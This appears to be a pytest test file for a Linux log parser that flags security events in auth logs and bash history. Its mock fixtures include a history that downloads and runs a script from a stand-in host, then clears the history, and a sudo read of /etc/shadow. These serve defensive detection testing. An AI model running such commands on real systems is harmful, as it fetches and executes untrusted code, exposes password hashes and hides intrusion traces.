import pytest
import tempfile
import os
from parsers.linux_log_parser import parse_auth_log, parse_bash_history

def test_parse_auth_log_nonexistent_file():
    """Test that nonexistent auth log returns empty list"""
    events = parse_auth_log('/nonexistent/auth.log')
    assert events == []

def test_parse_auth_log_with_content():
    """Test parsing of auth log content"""
    with tempfile.NamedTemporaryFile(mode='w', suffix='.log', delete=False) as f:
        # Mock auth log entries
        log_content = '''Mar 15 10:30:01 server sshd[1234]: Failed password for root from 192.168.1.100 port 22 ssh2
Mar 15 10:30:05 server sshd[1234]: Failed password for root from 192.168.1.100 port 22 ssh2
Mar 15 10:30:10 server sshd[1234]: Failed password for root from 192.168.1.100 port 22 ssh2
Mar 15 10:30:15 server sshd[1234]: Failed password for root from 192.168.1.100 port 22 ssh2
Mar 15 10:30:20 server sshd[1234]: Failed password for root from 192.168.1.100 port 22 ssh2
Mar 15 10:31:00 server sudo: admin : TTY=pts/0 ; PWD=/home/admin ; USER=root ; COMMAND=/bin/cat /etc/shadow
Mar 15 10:32:00 server useradd[1235]: new user: testuser, UID=1001, GID=1001, home=/home/testuser, shell=/bin/bash
'''
        f.write(log_content)
        temp_file = f.name
    
    try:
        events = parse_auth_log(temp_file)
        assert len(events) > 0
        
        # Check for failed login detection
        failed_logins = [e for e in events if e['event_type'] == 'login_failed']
        assert len(failed_logins) >= 5
        
        # Check for sudo command detection
        sudo_events = [e for e in events if 'sudo' in e.get('description', '').lower()]
        assert len(sudo_events) > 0
        
        # Check for user creation detection
        user_events = [e for e in events if e['event_type'] == 'account_created']
        assert len(user_events) > 0
        
    finally:
        os.unlink(temp_file)

def test_parse_bash_history_nonexistent_file():
    """Test that nonexistent bash history returns empty list"""
    events = parse_bash_history('/nonexistent/.bash_history')
    assert events == []

def test_parse_bash_history_with_content():
    """Test parsing of bash history content"""
    with tempfile.NamedTemporaryFile(mode='w', suffix='.history', delete=False) as f:
        # Mock bash history
        history_content = '''ls -la
cd /tmp
wget http://suspicious.com/malware.sh
chmod +x malware.sh
./malware.sh
rm -f malware.sh
history -c
'''
        f.write(history_content)
        temp_file = f.name
    
    try:
        events = parse_bash_history(temp_file)
        assert len(events) > 0
        
        # Check for suspicious command detection
        suspicious_commands = [e for e in events if e['event_type'] == 'suspicious_command']
        assert len(suspicious_commands) > 0
        
        # Check for wget command
        wget_events = [e for e in events if 'wget' in e.get('description', '')]
        assert len(wget_events) > 0
        
    finally:
        os.unlink(temp_file)

def test_parse_bash_history_empty_file():
    """Test parsing of empty bash history"""
    with tempfile.NamedTemporaryFile(mode='w', suffix='.history', delete=False) as f:
        f.write('')
        temp_file = f.name
    
    try:
        events = parse_bash_history(temp_file)
        assert isinstance(events, list)
    finally:
        os.unlink(temp_file)
